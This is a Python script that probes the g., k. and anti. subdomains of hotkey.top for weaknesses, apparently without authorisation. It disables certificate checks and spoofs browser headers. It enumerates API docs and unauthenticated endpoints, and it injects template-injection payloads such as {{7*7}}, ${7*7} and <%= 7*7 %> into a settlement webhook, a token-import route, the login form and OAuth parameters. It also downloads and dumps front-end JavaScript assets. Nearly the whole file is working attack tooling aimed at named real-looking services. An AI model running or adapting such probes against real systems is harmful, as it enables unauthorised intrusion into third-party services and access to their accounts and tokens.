#!/usr/bin/env python3
import json, ssl, time, urllib.request, urllib.error, hashlib

ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def req(url, method="GET", body=None, extra=None, timeout=25):
    h = {"User-Agent": UA, "Accept": "*/*", "Connection": "close"}
    host = url.split("/")[2]
    h["Origin"] = "https://" + host
    h["Referer"] = "https://" + host + "/"
    if body is not None:
        if isinstance(body, (dict, list)):
            body = json.dumps(body).encode(); h["Content-Type"]="application/json"
        elif isinstance(body, str):
            body = body.encode(); h["Content-Type"]="application/json"
    if extra: h.update(extra)
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    t=time.time()
    try:
        resp = urllib.request.urlopen(r, timeout=timeout, context=ctx)
        b = resp.read(400000); code=resp.status; hd=dict(resp.headers)
    except urllib.error.HTTPError as e:
        code=e.code; hd=dict(e.headers or {})
        try: b=e.read(400000)
        except Exception: b=b""
    except Exception as e:
        return {"code":0,"err":str(e)[:120],"dt":round(time.time()-t,1),"body":b"","ct":""}
    return {"code":code,"dt":round(time.time()-t,1),"body":b,"ct":hd.get("Content-Type","")}

def log(*a): print(*a, flush=True)

def show(label, url, method="GET", body=None, extra=None, maxlen=700):
    r = req(url, method, body, extra)
    t = r["body"].decode("utf-8","replace")
    log("=== %s %s %s -> %s len=%s dt=%s" % (label, method, url, r["code"], len(r["body"]), r["dt"]))
    log(t[:maxlen].replace("\n","\\n"))
    return r

G="https://g.hotkey.top"; K="https://k.hotkey.top"; A="https://anti.hotkey.top"

# 1. g.hotkey.top docs/openapi (FastAPI schema may expose template endpoints)
for p in ["/openapi.json","/api/openapi.json","/docs","/api/docs","/redoc"]:
    r=req(G+p)
    log("DOC", p, r["code"], len(r["body"]), r["body"][:120].decode("utf-8","replace").replace("\n"," "))

# 2. g.hotkey.top public endpoints
for p in ["/api/announcement/latest","/api/announcements","/api/announcements/latest","/api/health","/api/me","/api/webhook-settings","/api/webhook-settings/logs","/api/settings/notifications"]:
    show("g", G+p)

# 3. g.hotkey.top webhook receiver (maybe processes template)
show("g-webhook-empty", G+"/api/webhooks/bgg/settlement","POST", {})
show("g-webhook-payload", G+"/api/webhooks/bgg/settlement","POST", {"bgg_member_id":"1","amount":1,"username":"{{7*7}}"})
show("g-webhook-tpl", G+"/api/webhooks/bgg/settlement","POST", {"bgg_member_id":"1","amount":"{{7*7}}","message":"${7*7}","note":"<%= 7*7 %>"})

# 4. g.hotkey.top import-tokens (auth gated; check validation/schema before auth)
show("g-import-empty", G+"/api/accounts/import-tokens","POST", {})
show("g-import-malformed", G+"/api/accounts/import-tokens","POST", "{bad json")
show("g-import-tpl", G+"/api/accounts/import-tokens","POST", {"text":"{{7*7}}\n${7*7}\n<%= 7*7 %>","on_existing":"{{7*7}}"})
show("g-import-json", G+"/api/accounts/import-tokens","POST", {"text": json.dumps({"refresh_token":"1//0g{{7*7}}","client_id":"{{7*7}}","client_secret":"${7*7}"})})
show("g-import-arr", G+"/api/accounts/import-tokens","POST", {"text":[{"refresh_token":"1//0gx","client_id":"a","client_secret":"b"}]})

# 5. g.hotkey.top check / pipeline / google auth url
show("g-check", G+"/api/accounts/check","POST", {"account_id":1})
show("g-pipeline", G+"/api/accounts/pipeline/batch","POST", {"ids":[1]})
show("g-gauth", G+"/api/auth/google/url")
show("g-gauth2", G+"/api/auth/google/url?redirect_uri=https://g.hotkey.top/&state={{7*7}}")

# 6. g.hotkey.top auth/login (turnstile gate; error text reflection)
show("g-login-tpl", G+"/api/login","POST", {"username":"{{7*7}}","password":"${7*7}"})
show("g-login-empty", G+"/api/login","POST", {})

# 7. k.hotkey.top notification settings + assets
show("k-settings-notif", K+"/api/settings/notifications")
show("k-settings-usage", K+"/api/settings/usage-sync-alert")
show("k-settings-vk", K+"/api/settings/vk-settlement-push")
show("k-ann-latest", K+"/api/announcements/latest")
for a in ["UploadNotificationConfig-BSJT7Qw9.js","AnnouncementManagement-BrqA4G0-.js"]:
    r=req(K+"/assets/"+a)
    log("ASSET", a, r["code"], len(r["body"]), r["body"][:100].decode("utf-8","replace").replace("\n"," "))
    open("/tmp/"+a, "wb").write(r["body"])
    log("BASEDUMP", a, r["body"][:20000].decode("utf-8","replace"))

# 8. anti.hotkey.top templates anon
for p in ["/api/templates","/api/auth/me","/api/keys"]:
    show("anti", A+p)

log("DONE")
